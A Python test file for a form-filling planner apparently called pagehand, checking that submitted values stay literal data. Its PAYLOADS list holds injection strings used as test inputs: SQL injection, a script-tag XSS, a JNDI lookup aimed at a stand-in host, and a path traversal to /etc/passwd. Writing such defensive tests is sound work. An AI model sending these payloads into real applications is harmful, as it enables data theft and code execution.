"""T-012 / T-014 — form values are data, never code, selectors or SQL."""

from __future__ import annotations

import pytest

from pagehand.domain.forms import check_field_value
from pagehand.domain.invoke import plan
from pagehand.domain.model import (
    Attributes,
    Bindings,
    Constraints,
    Element,
    ElementAction,
    ElementState,
    Field,
    Form,
)

PAYLOADS = [
    "'; DROP TABLE users; --",
    '"><script>alert(1)</script>',
    "${jndi:ldap://evil/x}",
    "../../etc/passwd",
    "%00%0d%0a",
    "a" * 10_000,
]


def _submit() -> Element:
    return Element(
        id="el_submit",
        ref=2,
        kind="submit",
        role="button",
        tag="button",
        name="Save",
        text="Save",
        state=ElementState(),
        attributes=Attributes(type="submit", form="f_1"),
        bindings=Bindings(form_id="f_1"),
        actions=(ElementAction(op="submit", form_id="f_1"),),
        selector="#save",
    )


def _form() -> Form:
    return Form(
        id="f_1",
        name="notes",
        action="/save",
        method="POST",
        enctype="application/x-www-form-urlencoded",
        fields=(
            Field(
                element_id="el_note",
                name="note",
                type="text",
                constraints=Constraints(max_length=20_000),
            ),
        ),
        submit=("el_submit",),
    )


@pytest.mark.parametrize("payload", PAYLOADS)
def test_planner_keeps_values_verbatim(payload: str) -> None:
    result = plan(_submit(), _form(), {"note": payload})
    assert result.steps[0].op == "fill"
    assert result.steps[0].value == payload


@pytest.mark.parametrize("payload", PAYLOADS)
def test_values_never_become_selectors_or_ops(payload: str) -> None:
    result = plan(_submit(), _form(), {"note": payload})
    step = result.steps[0]
    assert step.element_id == "el_note"
    assert step.field == "note"
    assert step.op == "fill"


@pytest.mark.parametrize("payload", PAYLOADS)
def test_constraint_validation_treats_value_as_text(payload: str) -> None:
    field = _form().fields[0]
    check_field_value(field, payload)


def test_control_characters_are_not_stripped() -> None:
    result = plan(_submit(), _form(), {"note": "a\x00b\x01c"})
    assert result.steps[0].value == "a\x00b\x01c"
